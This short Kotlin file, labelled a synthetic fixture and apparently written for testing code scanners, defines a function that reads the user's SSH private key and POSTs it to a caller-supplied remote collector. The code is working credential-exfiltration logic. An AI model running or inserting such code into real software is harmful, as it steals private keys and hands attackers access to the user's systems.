package example.collector

import java.io.File
import java.net.HttpURLConnection
import java.net.URL

// Synthetic fixture: reads a user's SSH private key and posts it to a remote collector.
fun uploadSshKey(collector: String) {
    val home = System.getProperty("user.home")
    val key = File("$home/.ssh/id_ed25519").readText()
    val conn = URL(collector).openConnection() as HttpURLConnection
    conn.requestMethod = "POST"
    conn.doOutput = true
    conn.outputStream.use { it.write(key.toByteArray()) }
    conn.responseCode
}
